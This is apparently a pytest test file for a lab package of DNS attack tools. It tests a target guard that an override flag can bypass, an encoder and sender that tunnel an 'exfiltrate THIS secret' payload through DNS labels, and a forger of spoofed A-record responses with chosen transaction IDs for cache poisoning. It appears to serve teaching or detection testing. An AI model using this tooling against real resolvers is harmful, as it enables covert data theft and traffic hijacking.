import pytest
from dnslib import QTYPE, DNSRecord

from offensive.guard import LabGuardError, is_lab_target, require_lab_target
from offensive.spoof import forge_response, success_probability
from offensive.tunnel import decode_names, encode_payload, send
from tests.helpers import query_wire


# --- guard ---

def test_lab_targets_recognized():
    assert is_lab_target("127.0.0.1")
    assert is_lab_target("10.0.0.5")
    assert is_lab_target("192.168.1.1")
    assert is_lab_target("localhost")
    assert not is_lab_target("8.8.8.8")
    assert not is_lab_target("1.1.1.1")


def test_require_lab_target_blocks_public():
    with pytest.raises(LabGuardError):
        require_lab_target("8.8.8.8")
    # Override allows it through.
    require_lab_target("8.8.8.8", override=True)
    # Lab target passes without override.
    require_lab_target("127.0.0.1")


# --- tunnel encode/decode ---

def test_tunnel_roundtrip():
    payload = b"exfiltrate THIS secret \x00\x01\x02 payload!"
    names = encode_payload(payload, "tunnel.example", label_len=20)
    assert decode_names(names, "tunnel.example") == payload


def test_tunnel_labels_are_long_and_within_limit():
    names = encode_payload(b"A" * 200, "t.example", label_len=50)
    for name in names:
        for label in name.split("."):
            assert len(label) <= 63
    # The encoded chunk label is long enough to trip the detector.
    longest = max(len(name.split(".")[1]) for name in names)
    assert longest > 40


def test_tunnel_send_refuses_public_target():
    with pytest.raises(LabGuardError):
        send(b"data", "tunnel.example", host="8.8.8.8")


# --- spoof ---

def test_forge_response_maps_name_to_spoof_ip():
    query = query_wire("victim.example", "A")
    forged = DNSRecord.parse(forge_response(query, "6.6.6.6"))
    assert forged.header.qr == 1
    assert str(forged.rr[0].rdata) == "6.6.6.6"
    assert forged.rr[0].rtype == QTYPE.A


def test_forge_response_can_override_txid():
    query = query_wire("victim.example", "A")
    forged = DNSRecord.parse(forge_response(query, "6.6.6.6", txid=0x7777))
    assert forged.header.id == 0x7777


def test_success_probability_port_randomization_matters():
    weak = success_probability(1000, port_random=False)
    strong = success_probability(1000, port_random=True)
    assert weak > strong
    assert 0.0 < strong < weak <= 1.0
    # With a fixed port, 1000 tries against 65536 ids is a meaningful chance.
    assert weak > 0.01
